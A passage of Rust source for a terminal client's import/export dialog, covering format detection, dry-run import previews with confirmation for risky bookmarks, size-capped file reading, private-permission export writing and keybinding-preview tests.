//! Import / export screen. Export writes the store's JSON document (optionally with the
//! saved passwords sealed under a passphrase). Import always shows the store's dry-run
//! report first and only then lets the user apply it: the file is read once at preview time
//! and exactly those bytes and options are applied (changing anything throws the preview
//! away), and anything that runs or types something, or points a bookmark somewhere else, needs
//! an explicit extra confirmation. All file and database work runs through `app::bg`.

use crate::app::{AppRequest, DialogKind, Services, describe_store_error, services};
use crate::ui::list::virtual_list;
use crate::ui::modal::{ModalKey, dialog_footer, dialog_key, dialog_root, modal_frame};
use crate::ui::palette::{self, Palette, hsla};
use crate::ui::scroll::scroll_container;
use crate::ui::text_field::{FieldEvent, TextField};
use crate::ui::toast::ToastLevel;
use crate::ui::widgets::{
    ButtonKind, button, checkbox, message, segment, segmented, segmented_fit,
};
use gpui::{
    AnyElement, AppContext, Context, Entity, EventEmitter, FocusHandle, Focusable, IntoElement,
    KeyDownEvent, ParentElement, PathPromptOptions, Render, ScrollHandle, Styled, Subscription,
    UniformListScrollHandle, Window, div, px,
};
use nekoterm_store::Error as StoreError;
use nekoterm_store::exchange::{Action, ExportOptions, ImportOptions, ImportReport, MergeStrategy};
use nekoterm_store::importers::{
    CompetitorFormat, DetectedImport, MAX_FILE_BYTES as MAX_COMPETITOR_FILE, ParsedImport,
    detect_import_bytes, load_live_putty_sessions, parse_competitor_bytes,
};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use zeroize::Zeroizing;

// ------------------------------------------------------------------ pure helpers

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Detected {
    NekoTerm {
        has_secrets: bool,
    },
    /// A supported third-party terminal/SSH client export (PuTTY, MobaXterm, Tabby, Electerm, Windows Terminal).
    Competitor(CompetitorFormat),
    /// Unrecognised or malformed file (the reason is shown).
    Unknown(String),
}

impl From<DetectedImport> for Detected {
    fn from(d: DetectedImport) -> Self {
        match d {
            DetectedImport::NekoTerm { has_secrets } => Detected::NekoTerm { has_secrets },
            DetectedImport::Competitor(fmt) => Detected::Competitor(fmt),
            DetectedImport::Unknown(why) => Detected::Unknown(why),
        }
    }
}

impl Detected {
    pub fn describe(&self) -> String {
        match self {
            Detected::NekoTerm { has_secrets: true } => {
                "NekoTerm export, contains encrypted passwords".into()
            }
            Detected::NekoTerm { has_secrets: false } => "NekoTerm export".into(),
            Detected::Competitor(fmt) => fmt.label().to_string(),
            Detected::Unknown(reason) => reason.clone(),
        }
    }

    pub fn is_competitor(&self) -> bool {
        matches!(self, Detected::Competitor(_))
    }
}

/// Detect a native NekoTerm export or supported third-party export from raw bytes and path.
pub fn detect_format_bytes(path: &Path, bytes: &[u8]) -> Detected {
    detect_import_bytes(path, bytes).into()
}

/// Convenience wrapper for UTF-8 JSON text (primarily tests).
#[cfg(test)]
pub fn detect_format(json: &str) -> Detected {
    detect_format_bytes(Path::new("import.json"), json.as_bytes())
}

/// UTC calendar date of a unix time (days-from-civil inverse, Hinnant).
pub fn civil_from_unix(secs: i64) -> (i32, u32, u32) {
    let z = secs.div_euclid(86_400) + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    ((y + i64::from(m <= 2)) as i32, m, d)
}

pub fn default_export_name(y: i32, m: u32, d: u32) -> String {
    format!("nekoterm-export-{y:04}{m:02}{d:02}.json")
}

/// `<dir>/nekoterm-export-<yyyymmdd>.json` for the given unix time.
pub fn default_export_path(dir: &Path, unix_secs: i64) -> PathBuf {
    let (y, m, d) = civil_from_unix(unix_secs);
    dir.join(default_export_name(y, m, d))
}

fn now_secs() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs() as i64)
}

pub fn strategy_label(s: MergeStrategy) -> &'static str {
    match s {
        MergeStrategy::Skip => "Skip",
        MergeStrategy::Overwrite => "Overwrite",
        MergeStrategy::Duplicate => "Duplicate",
    }
}

pub fn strategy_explain(s: MergeStrategy) -> &'static str {
    match s {
        MergeStrategy::Skip => {
            "Items that already exist (same id) are kept as they are; the imported copy is ignored."
        }
        MergeStrategy::Overwrite => {
            "Items that already exist (same id) are replaced by the imported ones."
        }
        MergeStrategy::Duplicate => {
            "Items that already exist (same id) are imported again as new copies."
        }
    }
}

pub fn action_label(a: Action) -> &'static str {
    match a {
        Action::Created => "new",
        Action::Updated => "updated",
        Action::Skipped => "skipped",
        Action::Duplicated => "copy",
        Action::Invalid => "invalid",
    }
}

/// One line per kind with changes, for the report header.
pub fn summarize(r: &ImportReport) -> Vec<String> {
    let mut out = Vec::new();
    for (name, c) in [
        ("Groups", r.groups),
        ("Bookmarks", r.bookmarks),
        ("Profiles", r.profiles),
        ("Themes", r.themes),
        ("Quick commands", r.quick_commands),
        ("Layouts", r.layouts),
        ("Pinned folders", r.pinned_paths),
        ("Settings", r.settings),
    ] {
        if c.created + c.updated + c.skipped + c.duplicated == 0 {
            continue;
        }
        out.push(format!(
            "{name}: {} new, {} updated, {} copied, {} skipped",
            c.created, c.updated, c.duplicated, c.skipped
        ));
    }
    if r.secrets_imported > 0 {
        out.push(format!("Saved passwords: {}", r.secrets_imported));
    }
    if !r.secrets_dropped.is_empty() {
        out.push(format!(
            "Saved passwords removed because their bookmark points somewhere else: {}",
            r.secrets_dropped.len()
        ));
    }
    if out.is_empty() {
        out.push("Nothing to import.".into());
    }
    out
}

/// What the user must read and confirm before importing: bookmarks that run or type something,
/// and bookmarks that will point somewhere else. Empty when the import needs no extra confirmation.
pub fn confirmation_lines(r: &ImportReport) -> Vec<String> {
    use crate::ui::display::display_text;
    let mut out = Vec::new();
    for x in &r.risky {
        out.push(format!(
            "\"{}\" will use a {}",
            display_text(&x.title, 120),
            x.what.label()
        ));
    }
    for h in &r.host_changes {
        out.push(format!(
            "\"{}\" will point to {} instead of {}",
            display_text(&h.title, 120),
            display_text(&h.new, 120),
            display_text(&h.old, 120)
        ));
    }
    out
}

/// The new bookmarks that go to the same place as a bookmark already here, each naming that
/// bookmark, so the user can decide before importing (cancel, or edit the file or their bookmarks).
pub fn same_target_lines(r: &ImportReport) -> Vec<String> {
    use crate::ui::display::display_text;
    r.same_target
        .iter()
        .map(|x| {
            format!(
                "\"{}\" goes to {}, like your bookmark \"{}\"",
                display_text(&x.title, 120),
                display_text(&x.destination, 120),
                display_text(&x.existing_title, 120)
            )
        })
        .collect()
}

/// One-line totals for the toast after a real import.
pub fn toast_text(r: &ImportReport) -> String {
    // Only the ones that really ask before their first run.
    let quick = r.quick_unreviewed;
    let layouts_new = r.layouts.created + r.layouts.updated + r.layouts.duplicated;
    let pins_new = r.pinned_paths.created + r.pinned_paths.updated + r.pinned_paths.duplicated;
    let profiles = r.profiles.created + r.profiles.updated + r.profiles.duplicated;
    format!(
        "Imported {} bookmark(s), {} group(s), {} theme(s){}{}{}{}{}",
        r.bookmarks.created + r.bookmarks.updated + r.bookmarks.duplicated,
        r.groups.created + r.groups.updated + r.groups.duplicated,
        r.themes.created + r.themes.updated + r.themes.duplicated,
        if profiles > 0 {
            format!(", {profiles} profile(s)")
        } else {
            String::new()
        },
        if layouts_new > 0 {
            if r.layouts_unreviewed > 0 {
                format!(
                    ", {layouts_new} layout(s) ({} ask before running commands/remote panes)",
                    r.layouts_unreviewed
                )
            } else {
                format!(", {layouts_new} layout(s)")
            }
        } else {
            String::new()
        },
        // Imported quick commands ask before their first run; the toast says so.
        if quick > 0 {
            format!(", {quick} quick command(s) (each asks before its first run)")
        } else {
            String::new()
        },
        if pins_new > 0 {
            format!(", {pins_new} pinned folder(s)")
        } else {
            String::new()
        },
        if r.warnings.is_empty() {
            String::new()
        } else {
            format!(" ({} warning(s))", r.warnings.len())
        }
    )
}

/// The import state machine: one enum, no loose flags.
#[derive(Clone, Debug, PartialEq)]
pub enum ImportState {
    Idle,
    Previewing,
    Previewed(Box<ImportReport>),
    Importing,
    Done(Box<ImportReport>),
    Failed(String),
}

#[derive(Clone, Debug, PartialEq)]
pub enum ImportEvent {
    PreviewStarted,
    PreviewOk(Box<ImportReport>),
    ImportStarted,
    ImportOk(Box<ImportReport>),
    Failed(String),
    /// Any option (file, format, strategy, passphrase, ...) changed.
    OptionsChanged,
    /// A preview finished after an option changed while it ran: its result is for options that are
    /// no longer shown, so it is thrown away.
    Discard,
}

pub fn transition(s: ImportState, e: ImportEvent) -> ImportState {
    use ImportEvent as E;
    use ImportState as S;
    match (s, e) {
        (S::Idle | S::Previewed(_) | S::Done(_) | S::Failed(_), E::PreviewStarted) => S::Previewing,
        (S::Previewing, E::PreviewOk(r)) => S::Previewed(r),
        (S::Previewed(_), E::ImportStarted) => S::Importing,
        (S::Importing, E::ImportOk(r)) => S::Done(r),
        (S::Previewing | S::Importing, E::Failed(m)) => S::Failed(m),
        (S::Previewed(_) | S::Done(_) | S::Failed(_), E::OptionsChanged) => S::Idle,
        (S::Previewing, E::Discard) => S::Idle,
        // Everything else is not allowed: the state stays as it is (a busy state ignores option edits).
        (s, _) => s,
    }
}

impl ImportState {
    pub fn busy(&self) -> bool {
        matches!(self, ImportState::Previewing | ImportState::Importing)
    }
    pub fn can_import(&self) -> bool {
        matches!(self, ImportState::Previewed(_))
    }
    /// May the Import button act? A preview that lists commands, typed input or moved hosts also
    /// needs the user's explicit confirmation.
    pub fn may_apply(&self, confirmed: bool) -> bool {
        match self {
            ImportState::Previewed(r) => !r.needs_confirmation() || confirmed,
            _ => false,
        }
    }
}

/// A failure shown inline. `locked` offers the Unlock button.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct OpError {
    pub text: String,
    pub locked: bool,
    /// The export target already exists (the user may choose to overwrite it).
    pub exists: bool,
}

impl OpError {
    fn plain(t: impl Into<String>) -> OpError {
        OpError {
            text: t.into(),
            locked: false,
            exists: false,
        }
    }
}

impl From<StoreError> for OpError {
    fn from(e: StoreError) -> OpError {
        let locked = matches!(
            e,
            StoreError::VaultLocked | StoreError::VaultNotInitialised | StoreError::VaultChanged
        );
        let text = match &e {
            StoreError::BadExport(m) => format!("This file cannot be imported: {m}"),
            StoreError::WrongPassword => {
                "Wrong passphrase for the saved passwords in this file.".to_string()
            }
            other => describe_store_error(other),
        };
        OpError {
            text,
            locked,
            exists: false,
        }
    }
}

/// A native export of thousands of bookmarks is a few MB; the file is held in memory several times
/// (bytes, text, parsed document) while the store is locked for the apply, so the cap is far below
/// the old 256 MiB.
const MAX_FILE: u64 = 64 * 1024 * 1024;

fn read_file_bytes(path: &Path) -> Result<Vec<u8>, OpError> {
    use std::io::Read;
    let file = std::fs::File::open(path)
        .map_err(|e| OpError::plain(format!("Cannot read {}: {e}", path.display())))?;
    let md = file
        .metadata()
        .map_err(|e| OpError::plain(format!("Cannot read {}: {e}", path.display())))?;
    if !md.is_file() {
        return Err(OpError::plain(format!(
            "Cannot read {}: not a regular file.",
            path.display()
        )));
    }
    if md.len() > MAX_FILE {
        return Err(OpError::plain(
            "That file is larger than 64 MB; it is not an export.",
        ));
    }
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(str::to_ascii_lowercase)
        .unwrap_or_default();
    let max_for_ext = if ext == "json" || ext.is_empty() {
        MAX_FILE
    } else {
        MAX_COMPETITOR_FILE
    };
    if md.len() > max_for_ext {
        return Err(OpError::plain(
            "Third-party export files are limited to 16 MB.",
        ));
    }
    let mut bytes = Vec::with_capacity((md.len() as usize).min(1024 * 1024));
    file.take(max_for_ext + 1)
        .read_to_end(&mut bytes)
        .map_err(|e| OpError::plain(format!("Cannot read {}: {e}", path.display())))?;
    if bytes.len() as u64 > max_for_ext {
        return Err(OpError::plain(if max_for_ext == MAX_COMPETITOR_FILE {
            "Third-party export files are limited to 16 MB."
        } else {
            "That file is larger than 64 MB; it is not an export."
        }));
    }
    Ok(bytes)
}

/// Create a new file with owner-only permissions where the platform has them.
#[cfg(unix)]
fn create_private(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    use std::os::unix::fs::OpenOptionsExt;
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(path)?;
    f.write_all(bytes)?;
    f.sync_all()
}

#[cfg(not(unix))]
fn create_private(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(path)?;
    let done = nekoterm_core::platform::restrict_file(path)
        .and_then(|()| f.write_all(bytes))
        .and_then(|()| f.sync_all());
    drop(f);
    if done.is_err() {
        let _ = std::fs::remove_file(path);
    }
    done
}

/// Are these the same file (hard links and symlinks included)?
#[cfg(unix)]
fn same_file(a: &Path, b: &Path) -> bool {
    use std::os::unix::fs::MetadataExt;
    match (std::fs::metadata(a), std::fs::metadata(b)) {
        (Ok(x), Ok(y)) => x.dev() == y.dev() && x.ino() == y.ino(),
        _ => false,
    }
}

#[cfg(not(unix))]
fn same_file(_a: &Path, _b: &Path) -> bool {
    false
}

fn resolved(p: &Path) -> PathBuf {
    let abs = std::path::absolute(p).unwrap_or_else(|_| p.to_path_buf());
    if let Ok(c) = abs.canonicalize() {
        return c;
    }
    match (abs.parent(), abs.file_name()) {
        (Some(dir), Some(name)) => dir.canonicalize().map(|d| d.join(name)).unwrap_or(abs),
        _ => abs,
    }
}

fn path_matches(a: &Path, b: &Path) -> bool {
    #[cfg(windows)]
    {
        a.to_string_lossy()
            .eq_ignore_ascii_case(&b.to_string_lossy())
    }
    #[cfg(not(windows))]
    {
        a == b
    }
}

/// Is `path` the live database or one of its side files? Exporting onto it would destroy the data.
pub fn is_live_database(path: &Path, db: &Path) -> bool {
    let target = resolved(path);
    let db_resolved = resolved(db);
    let mut candidates = vec![db_resolved.clone()];
    for suffix in ["-wal", "-shm", "-journal"] {
        let mut name = db_resolved.as_os_str().to_os_string();
        name.push(suffix);
        candidates.push(PathBuf::from(name));
    }
    candidates
        .iter()
        .any(|c| path_matches(c, &target) || same_file(c, &target))
}

/// Write `bytes` to `path` through a temporary file created `0600` in the same directory and
/// renamed over the target, so the result is owner-only even when the file existed before
/// (with any mode) and a failure never leaves half a file behind.
fn write_private(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    let parent = path.parent().filter(|p| !p.as_os_str().is_empty());
    if let Some(parent) = parent {
        std::fs::create_dir_all(parent)?;
    }
    let dir = parent.unwrap_or_else(|| Path::new("."));
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_else(|| "export".into());
    let nonce: u64 = nekoterm_store::util::random_bytes::<8>()
        .map(u64::from_le_bytes)
        .unwrap_or_else(|_| u64::from(std::process::id()));
    let tmp = dir.join(format!(".{name}.{}.{nonce:016x}.tmp", std::process::id()));
    create_private(&tmp, bytes)?;
    std::fs::rename(&tmp, path).inspect_err(|_| {
        let _ = std::fs::remove_file(&tmp);
    })
}

/// BLOCKING. Returns the number of bookmarks written. Refuses the live database, and an existing
/// file unless `overwrite` (the error then has `exists` set so the dialog can ask).
#[cfg(test)]
pub fn run_export(
    svc: &Services,
    path: &Path,
    passphrase: Option<&str>,
    overwrite: bool,
) -> Result<usize, OpError> {
    run_export_report(svc, path, passphrase, overwrite).map(|(n, _)| n)
}

/// As [`run_export`], also returning how many saved secrets were left out because nothing proves
/// which address they belong to (they are never copied into a file, see `nekoterm_store::binding`).
pub fn run_export_report(
    svc: &Services,
    path: &Path,
    passphrase: Option<&str>,
    overwrite: bool,
) -> Result<(usize, usize), OpError> {
    let store = svc.store();
    if let Some(db) = store.path()
        && is_live_database(path, db)
    {
        return Err(OpError::plain(
            "That is the NekoTerm database itself. Choose another file.",
        ));
    }
    if let Ok(md) = std::fs::symlink_metadata(path) {
        if md.is_dir() {
            return Err(OpError::plain(format!(
                "{} is a folder. Choose a file name.",
                path.display()
            )));
        }
        if !overwrite {
            return Err(OpError {
                text: format!("{} already exists.", path.display()),
                locked: false,
                exists: true,
            });
        }
    }
    let (doc, skipped, export_lock) = match passphrase {
        Some(pass) => {
            let secrets = svc.secret_store()?;
            let lock_token = store.lock_token();
            let (doc, skipped) = store.export_with_report(&ExportOptions {
                secrets: Some((&*secrets, pass)),
                ..Default::default()
            })?;
            (doc, skipped, Some(lock_token))
        }
        None => {
            let (doc, skipped) = store.export_with_report(&ExportOptions::default())?;
            (doc, skipped, None)
        }
    };
    let n = doc.bookmarks.len();
    let json = Zeroizing::new(serde_json::to_string_pretty(&doc).map_err(StoreError::from)?);
    if export_lock.is_some_and(|t| !t.is_current()) {
        return Err(StoreError::VaultLocked.into());
    }
    write_private(path, json.as_bytes())
        .map_err(|e| OpError::plain(format!("Cannot write {}: {e}", path.display())))?;
    Ok((n, skipped.len()))
}

/// What the user chose on the import screen.
pub struct ImportRequest {
    pub path: PathBuf,
    pub strategy: MergeStrategy,
    pub include_settings: bool,
    pub include_passwords: bool,
    pub passphrase: Zeroizing<String>,
}

/// Frozen payload captured at preview time and replayed identically on apply.
pub enum ImportPayload {
    NekoTermJson(Zeroizing<String>),
    Competitor(Box<ParsedImport>),
}

/// The exact bytes/parsed export and options a preview ran with. The import applies this, never
/// a re-read file or the current state of the form.
pub struct ImportInput {
    pub payload: ImportPayload,
    pub strategy: MergeStrategy,
    pub include_settings: bool,
    pub include_passwords: bool,
    pub passphrase: Zeroizing<String>,
    pub detected: Detected,
}

/// BLOCKING. Read the file once and keep it (or the parsed third-party export) with the options.
pub fn load_import(req: &ImportRequest) -> Result<ImportInput, OpError> {
    let bytes = read_file_bytes(&req.path)?;
    let detected = detect_format_bytes(&req.path, &bytes);
    match detected {
        Detected::NekoTerm { .. } => {
            let body = bytes.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(&bytes);
            let json = std::str::from_utf8(body)
                .map_err(|_| {
                    OpError::plain(format!(
                        "Cannot read {}: file is not UTF-8.",
                        req.path.display()
                    ))
                })?
                .to_string();
            Ok(ImportInput {
                payload: ImportPayload::NekoTermJson(Zeroizing::new(json)),
                strategy: req.strategy,
                include_settings: req.include_settings,
                include_passwords: req.include_passwords,
                passphrase: Zeroizing::new(req.passphrase.to_string()),
                detected,
            })
        }
        Detected::Competitor(fmt) => {
            if bytes.len() as u64 > MAX_COMPETITOR_FILE {
                return Err(OpError::plain(
                    "Third-party export files are limited to 16 MB.",
                ));
            }
            let parsed = parse_competitor_bytes(fmt, &bytes)?;
            Ok(ImportInput {
                payload: ImportPayload::Competitor(Box::new(parsed)),
                strategy: req.strategy,
                include_settings: false,
                include_passwords: false,
                passphrase: Zeroizing::new(String::new()),
                detected,
            })
        }
        Detected::Unknown(_) => Err(OpError::plain(format!(
            "This file is {}.",
            detected.describe()
        ))),
    }
}

/// BLOCKING. Load sessions directly from the live Windows PuTTY Registry into a frozen `ImportInput`.
pub fn load_putty_registry_import(strategy: MergeStrategy) -> Result<ImportInput, OpError> {
    let parsed = load_live_putty_sessions()?;
    Ok(ImportInput {
        payload: ImportPayload::Competitor(Box::new(parsed)),
        strategy,
        include_settings: false,
        include_passwords: false,
        passphrase: Zeroizing::new(String::new()),
        detected: Detected::Competitor(CompetitorFormat::PuttyRegistry),
    })
}

/// BLOCKING. Run the import over `input`. A real run passes the confirmed preview as `expect`:
/// the store applies it only if it still does exactly what was previewed.
pub fn run_import(
    svc: &Services,
    input: &ImportInput,
    dry_run: bool,
    expect: Option<&ImportReport>,
) -> Result<ImportReport, OpError> {
    match &input.payload {
        ImportPayload::NekoTermJson(json) => {
            // The store is passed even when passwords are not being imported: an Overwrite that
            // moves a bookmark must also purge the old host's secret from an external backend
            // (nekoterm_store::binding already makes it unusable; this removes it and reports it).
            // Unavailable then is not an error.
            let secrets = if input.include_passwords {
                Some(svc.secret_store()?)
            } else {
                svc.secret_store().ok()
            };
            let pass = (!input.passphrase.is_empty()).then(|| input.passphrase.as_str());
            let opts = ImportOptions {
                strategy: input.strategy,
                dry_run,
                passphrase: if input.include_passwords { pass } else { None },
                secrets: secrets.as_deref(),
                include_settings: input.include_settings,
                expect,
                ..Default::default()
            };
            Ok(svc.store().import_json(json, &opts)?)
        }
        ImportPayload::Competitor(parsed) => {
            // Never require the vault to be unlocked for third-party imports; pass the secret
            // store opportunistically solely so Overwrite destination changes unbind old secrets.
            let secrets = svc.secret_store().ok();
            let opts = ImportOptions {
                strategy: input.strategy,
                dry_run,
                passphrase: None,
                secrets: secrets.as_deref(),
                include_settings: false,
                expect,
                ..Default::default()
            };
            Ok(svc.store().import_parsed(parsed, &opts)?)
        }
    }
}

/// BLOCKING.
pub fn run_inspect(path: &Path) -> Result<Detected, OpError> {
    let bytes = read_file_bytes(path)?;
    Ok(detect_format_bytes(path, &bytes))
}

// ------------------------------------------------------------------------ dialog

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Tab {
    Export,
    Import,
}

/// Which tab the dialog opens on. An entry point that says "Import" opens on Import with its file
/// field focused; the palette's "Import / export" entry opens on Export.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum StartTab {
    Export,
    Import,
}

impl StartTab {
    fn tab(self) -> Tab {
        match self {
            StartTab::Export => Tab::Export,
            StartTab::Import => Tab::Import,
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum ExportState {
    Idle,
    Working,
    Done(String),
    Failed(OpError),
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum ImportSource {
    File,
    #[cfg_attr(not(windows), allow(dead_code))]
    PuttyRegistry,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum PathEditAction {
    Ignore,
    InvalidatePreview,
    Changed,
    Submit { reset_source: bool },
}

/// Pure decision for `import_path` edits/submits so `Importing` ignores edits, `Previewing` still
/// invalidates the in-flight preview on edits, and submitting a file path after PuTTY Registry
/// resets the source and invalidates the preview.
fn path_edit_action(state: &ImportState, source: ImportSource, is_submit: bool) -> PathEditAction {
    if matches!(state, ImportState::Importing) {
        return PathEditAction::Ignore;
    }
    if matches!(state, ImportState::Previewing) {
        return if is_submit {
            PathEditAction::Ignore
        } else {
            PathEditAction::InvalidatePreview
        };
    }
    if is_submit {
        PathEditAction::Submit {
            reset_source: source != ImportSource::File,
        }
    } else {
        PathEditAction::Changed
    }
}

pub struct ImportExportDialog {
    tab: Tab,
    export_path: Entity<TextField>,
    export_pass: Entity<TextField>,
    export_pass2: Entity<TextField>,
    export_secrets: bool,
    export_state: ExportState,
    import_path: Entity<TextField>,
    import_pass: Entity<TextField>,
    import_source: ImportSource,
    #[cfg(windows)]
    has_putty_registry: bool,
    strategy: MergeStrategy,
    include_settings: bool,
    include_passwords: bool,
    detected: Option<Detected>,
    /// The bytes and options the shown preview ran with; the import applies exactly these.
    preview_input: Option<Arc<ImportInput>>,
    /// The user ticked "I have read this" for a preview that needs it.
    confirmed: bool,
    state: ImportState,
    /// Bumped by every option change; a preview whose generation is not current is discarded.
    options_gen: u64,
    preview_gen: u64,
    error: Option<OpError>,
    changes_list: UniformListScrollHandle,
    warn_scroll: ScrollHandle,
    /// What the real keybindings loader makes of the shortcuts this import leaves behind.
    key_notes: Vec<String>,
    body_scroll: ScrollHandle,
    focus: FocusHandle,
    /// Bumped by every edit of the path; a pending look into the file that is not current is dropped.
    inspect_gen: u64,
    _inspect_task: Option<gpui::Task<()>>,
    /// Where the "Preview" heading was drawn last, and whether the next frame should bring it into view.
    heading_bounds: std::rc::Rc<std::cell::Cell<Option<gpui::Bounds<gpui::Pixels>>>>,
    scroll_to_heading: std::rc::Rc<std::cell::Cell<bool>>,
    export_fields_enabled: bool,
    import_fields_enabled: bool,
    _subs: Vec<Subscription>,
}

impl EventEmitter<AppRequest> for ImportExportDialog {}

impl Focusable for ImportExportDialog {
    fn focus_handle(&self, _cx: &gpui::App) -> FocusHandle {
        self.focus.clone()
    }
}

const ROW_H: f32 = 22.0;

/// One line of the preview for a stored keybinding: the action's title, its chord, and a flag
/// for what asks before it runs or will not be applied. `id` and `chord` are as stored in the file.
fn keybinding_line(id: &str, chord: &str) -> String {
    if chord == nekoterm_store::exchange::KEYBINDING_REMOVED {
        let l = crate::actions::describe_stored(id, "");
        return format!("{}: binding removed", l.title);
    }
    let l = crate::actions::describe_stored(id, chord);
    let mut flag = match (&l.refused, l.external) {
        (Some(why), _) => format!("  [will not be applied: {why}]"),
        (None, true) => "  [opens a bookmark; asks before its first run]".to_string(),
        (None, false) => String::new(),
    };
    if l.refused.is_none() && l.terminal_use.is_some() {
        flag.push_str("  [a key terminal programs use]");
    }
    format!("{}: {}{flag}", l.title, l.chord)
}

/// What the real loader ([`crate::actions::Keymap::from_overrides`]) makes of the stored
/// keybindings `after` (the current ones combined with the imported ones, exactly as the import
/// will leave them): entries it will not apply, duplicates, shared chords, the stored-entry limit,
/// essential shortcuts it keeps, and keys terminal programs use. Untrusted text is sanitised.
pub fn keybinding_notes(after: &std::collections::BTreeMap<String, String>) -> Vec<String> {
    use crate::ui::display::display_text;
    const MAX_NOTES: usize = 60;
    let km = crate::actions::Keymap::from_overrides(after);
    let mut out = Vec::new();
    let mut listed: Vec<_> = km.problems().iter().collect();
    listed.sort_by_key(|p| p.over_limit == 0); // the stored-entry limit first
    let shown = listed.len().min(12);
    for p in listed.into_iter().take(12) {
        out.push(if p.over_limit > 0 {
            display_text(&p.reason, 200)
        } else {
            format!(
                "Not applied, kept as stored: \"{}\" = \"{}\" ({})",
                display_text(&p.key, 70),
                display_text(&p.value, 30),
                display_text(&p.reason, 120)
            )
        });
    }
    let hidden = km.problem_count() - shown;
    if hidden > 0 {
        out.push(format!("{hidden} more stored keybindings were not applied"));
    }
    // Each kind of finding is capped on its own so a flood of one cannot hide the others.
    let conflicts = km.conflicts();
    for (a, b, c) in conflicts.iter().take(8) {
        out.push(format!(
            "Conflict: \"{}\" and \"{}\" both use {}; neither would run",
            display_text(&a.title(), 60),
            display_text(&b.title(), 60),
            c.pretty()
        ));
    }
    if conflicts.len() > 8 {
        out.push(format!("... and {} more shared keys", conflicts.len() - 8));
    }
    let flagged: Vec<_> = km
        .rows()
        .into_iter()
        .filter(|a| km.terminal_flag(a).is_some())
        .collect();
    for a in flagged.iter().take(8) {
        out.push(format!(
            "\"{}\" uses {}, a key terminal programs use",
            display_text(&a.title(), 60),
            km.label(a).unwrap_or_default()
        ));
    }
    if flagged.len() > 8 {
        out.push(format!(
            "... and {} more keys terminal programs use",
            flagged.len() - 8
        ));
    }
    if out.len() > MAX_NOTES {
        let more = out.len() - MAX_NOTES;
        out.truncate(MAX_NOTES);
        out.push(format!("... and {more} more"));
    }
    out
}

#[cfg(test)]
mod keybinding_line_tests {
    use super::{keybinding_line, keybinding_notes};
    use std::collections::BTreeMap;

    #[test]
    fn the_preview_runs_the_real_loader_on_the_result() {
        // A shared chord, a key terminal programs use, an entry the loader refuses, and more than
        // the stored-entry limit: all of it comes from the loader, not from per-entry guesses.
        let mut after: BTreeMap<String, String> = BTreeMap::new();
        after.insert("new_tab".into(), "alt-9".into());
        after.insert("close_tab".into(), "alt-9".into());
        after.insert("open_bookmark:id=a".into(), "ctrl-shift-c".into());
        after.insert("toggle_sidebar".into(), "alt-x".into());
        for i in 0..520 {
            after.insert(format!("open_bookmark:id=b{i:04}"), "ctrl-alt-j".into());
        }
        let t = keybinding_notes(&after).join("\n");
        assert!(t.contains("Conflict"), "{t}");
        assert!(t.contains("copy and paste"), "{t}");
        assert!(t.contains("key terminal programs use"), "{t}");
        assert!(t.contains("were not read"), "the limit: {t}");
    }

    #[test]
    fn lines_name_the_action_the_chord_and_what_needs_attention() {
        assert_eq!(
            keybinding_line("new_tab", "ctrl-shift-j"),
            "New local tab: Ctrl+Shift+J"
        );
        let l = keybinding_line("open_bookmark:id=abc", "alt-1");
        assert!(l.starts_with("Open bookmark abc: Alt+1"), "{l}");
        assert!(l.contains("opens a bookmark"), "{l}");
        let l = keybinding_line("open_bookmark:id=abc", "ctrl-c");
        assert!(l.contains("will not be applied"), "{l}");
        let l = keybinding_line("nope", "alt-1");
        assert!(
            l.contains("will not be applied") && l.starts_with("nope"),
            "{l}"
        );
        assert_eq!(
            keybinding_line("new_tab", nekoterm_store::exchange::KEYBINDING_REMOVED),
            "New local tab: binding removed"
        );
    }
}

impl ImportExportDialog {
    pub fn new_on(
        start: StartTab,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> ImportExportDialog {
        let dir = nekoterm_store::default_export_dir();
        let default_path = default_export_path(&dir, now_secs())
            .to_string_lossy()
            .to_string();
        let export_path = cx.new(|cx| TextField::new("export-path", cx).with_text(&default_path));
        let export_pass = cx.new(|cx| {
            TextField::new("export-pass", cx)
                .masked()
                .placeholder("Passphrase for the saved passwords")
        });
        let export_pass2 = cx.new(|cx| {
            TextField::new("export-pass2", cx)
                .masked()
                .placeholder("Repeat the passphrase")
        });
        let import_path = cx.new(|cx| {
            TextField::new("import-path", cx)
                .placeholder("Path to the file to import (.json, .reg, .mxtsessions, .yaml, .yml)")
        });
        let import_pass = cx.new(|cx| {
            TextField::new("import-pass", cx)
                .masked()
                .placeholder("Passphrase of the saved passwords in the file")
        });
        let mut subs = Vec::new();
        for f in [&export_path, &export_pass, &export_pass2] {
            subs.push(cx.subscribe_in(
                f,
                window,
                |this, _f, ev: &FieldEvent, window, cx| match ev {
                    FieldEvent::Changed => {
                        if !matches!(this.export_state, ExportState::Working) {
                            this.export_state = ExportState::Idle;
                        }
                        cx.notify();
                    }
                    FieldEvent::Submit => this.start_export(false, window, cx),
                    FieldEvent::Cancel => this.request_close(cx),
                },
            ));
        }
